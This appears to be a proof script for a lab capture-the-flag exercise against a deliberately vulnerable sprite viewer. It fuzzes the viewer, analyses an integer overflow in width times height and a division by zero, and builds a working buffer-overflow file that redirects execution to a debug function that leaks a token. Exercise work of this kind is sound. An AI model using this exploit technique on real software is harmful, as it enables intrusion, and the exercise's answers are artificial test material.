# Proof for the mission "Find the bug" (sprite64.exe, console; it crashes on purpose, so this lives in the lab VM).
#  1. the good file draws; the three refusals refuse
#  2. sprite_fuzz.py, 1500 runs, seed 1: two kinds of crash; the kept files crash again with the same code
#  3. the proof-of-control file (width 1010h, height 10h, 1027 filler bytes, then the address of the debug overlay):
#     the program prints the overlay with the token, which is in no file; and exits normally
#  4. what does not work: filler of 1024 (the pointer is not there), a pointer of 41 41 41.., a file one row short
import ctypes, os, shutil, struct, subprocess, sys, tempfile
ctypes.windll.kernel32.SetErrorMode(0x8003)
HERE = os.path.dirname(os.path.abspath(__file__)); TOOLS = os.path.join(HERE, '..', 'tools'); BIN = os.path.join(HERE, '..', '..', 'public', 'bin')
OUT = os.path.expanduser('~'); T = tempfile.mkdtemp()
log = open(os.path.join(OUT, 'zf_sprite_runs.txt'), 'w', newline='\n')
def say(title, lines):
    log.write('## %s\n%s\n' % (title, '\n'.join(lines))); print('   ## ' + title); print('\n'.join('      ' + l for l in lines[:20]))
for f in ('sprite64.exe', 'hero.bspr'): shutil.copy(os.path.join(BIN, f), os.path.join(T, f))
hero = open(os.path.join(T, 'hero.bspr'), 'rb').read(); exe = open(os.path.join(T, 'sprite64.exe'), 'rb').read()
n = 0
def run(data, name='t.bspr'):
    global n; n += 1
    open(os.path.join(T, name), 'wb').write(data)
    r = subprocess.run([os.path.join(T, 'sprite64.exe'), name], cwd=T, capture_output=True, timeout=30)
    return r.returncode & 0xFFFFFFFF, [l.rstrip() for l in r.stdout.decode('latin-1').replace('\r', '').split('\n')][:-1]
def sprite(w, h, mode, pal, pixels): return b'BSPR' + struct.pack('<HHBB', w, h, mode, len(pal)) + pal + pixels
rc, out = run(hero, 'hero.bspr'); say('sprite64.exe hero.bspr', out); assert rc == 0 and out[1] == '16x16, 4 colours' and len(out) == 18 and out[3] == '      ####'
rc, out = run(sprite(16, 16, 1, b' #@:', hero[14:])); say('the same sprite with mode 1', out); assert rc == 0 and out[3] == '......####......'
rc, out = run(sprite(16, 16, 2, b' #@:', hero[14:])); assert rc == 0 and out[3] == '      ####', 'mode 2 is turned into mode 0'
res = []
for title, data, want in (('first byte changed', b'X' + hero[1:], 'Not a sprite file.'), ('17 colours', sprite(16, 16, 0, b'0123456789abcdefg', hero[14:]), 'Too many colours.'),
                          ('33 x 32 = 1056 pixels', sprite(33, 32, 0, b' #@:', bytes(1056)), 'Sprite too large.'), ('32 x 32 = 1024 pixels', sprite(32, 32, 1, b' #@:', bytes(1024)), None)):
    rc, out = run(data); res.append('%s: exit code %d, %s' % (title, rc, out[1] if want else 'drawn, %d lines' % (len(out) - 2)))
    assert (rc, out[1]) == (1, want) if want else (rc == 0 and len(out) == 34), (title, rc, out[:3])
say('files it should refuse, and the biggest it should take', res)
# 2. the fuzzer
r = subprocess.run([sys.executable, os.path.join(TOOLS, 'sprite_fuzz.py'), 'sprite64.exe', 'hero.bspr', '1500', '1'], cwd=T, capture_output=True, text=True, timeout=900)
fz = [l.rstrip() for l in (r.stdout + r.stderr).split('\n') if l.strip()]; n += 1500
say('python sprite_fuzz.py sprite64.exe hero.bspr 1500 1', fz)
assert fz[0].startswith('1500 runs, ') and fz[0].endswith(' 2 kinds'), fz[0]
assert any(l.startswith('C0000005 access violation: ') for l in fz) and any(l.startswith('C0000094 division by zero: ') for l in fz), fz
for code in (0xC0000005, 0xC0000094):
    data = open(os.path.join(T, 'crash_%08X.bspr' % code), 'rb').read()
    assert run(data)[0] == code
    shutil.copy(os.path.join(T, 'crash_%08X.bspr' % code), os.path.join(OUT, 'zf_crash_%08X.bspr' % code))
    if code == 0xC0000094: assert data[9] == 0, 'division by zero = no colours'
    else:
        w, h = struct.unpack_from('<HH', data, 4); res = 'crash_C0000005.bspr: width %d, height %d, product %d, low 16 bits %d' % (w, h, w * h, (w * h) & 0xFFFF)
        say('the header of the access violation', [res]); assert w * h > 65535 and (w * h) & 0xFFFF <= 1024
rc, out = run(sprite(16, 16, 0, b'', hero[14:])); say('16 x 16 with 0 colours', ['exit code %08X' % rc] + out[1:]); assert rc == 0xC0000094
# 3. control
assert exe[0x6E0] == 0x55 and exe[0x6DF] in (0xCC, 0x90, 0x00, 0x1F, 0x44, 0x84), 'draw_debug starts at 1400012E0'
TOKEN = b'BSPR-TKN-4471-OFFBY1'; assert TOKEN not in exe and TOKEN not in hero
poc = sprite(0x1010, 0x10, 0, b' #@:', b'A' * 1027 + struct.pack('<Q', 0x1400012E0))
rc, out = run(poc, 'poc.bspr'); say('sprite64.exe poc.bspr', ['exit code %d' % rc] + out)
assert rc == 0 and out == ['Sprite 64 - Blinksoft asset viewer', '4112x16, 4 colours', '[dev overlay] 4112x16, asset server token: ' + TOKEN.decode()]
shutil.copy(os.path.join(T, 'poc.bspr'), os.path.join(OUT, 'zf_poc.bspr'))
rc, out = run(sprite(0x1010, 0x10, 0, b' #@:', b'A' * 1027 + b'\xE0\x12')); assert rc == 0 and out[2].startswith('[dev overlay]'), 'two bytes are enough: the rest of the pointer is already right'
rc, out = run(sprite(0x100, 0x100, 1, b'#', b'B' * 1027 + struct.pack('<Q', 0x1400012E0))); assert rc == 0 and out[1:] == ['256x256, 1 colours', '[dev overlay] 256x256, asset server token: ' + TOKEN.decode()]
# 4. what does not work
res = []
for title, data in (('1024 filler bytes, then the address', sprite(0x1010, 0x10, 0, b' #@:', b'A' * 1024 + struct.pack('<Q', 0x1400012E0))),
                    ('1027 filler bytes, then 41 41 41 41 41 41 41 41', sprite(0x1010, 0x10, 0, b' #@:', b'A' * 1035)),
                    ('1027 filler bytes, then the address, width 20h height 20h', sprite(0x20, 0x20, 1, b' #@:', b'A' * 1027 + struct.pack('<Q', 0x1400012E0)))):
    rc, out = run(data); res.append('%s: exit code %s, %s' % (title, '%08X' % rc if rc > 9 else rc, 'overlay' if any('dev overlay' in l for l in out) else 'no overlay'))
say('three files that miss', res)
assert res[0].endswith('C0000005, no overlay') and res[1].endswith('C0000005, no overlay') and res[2].endswith(': exit code 0, no overlay'), res
log.close(); shutil.rmtree(T, ignore_errors=True); print('all good: %d runs' % n)
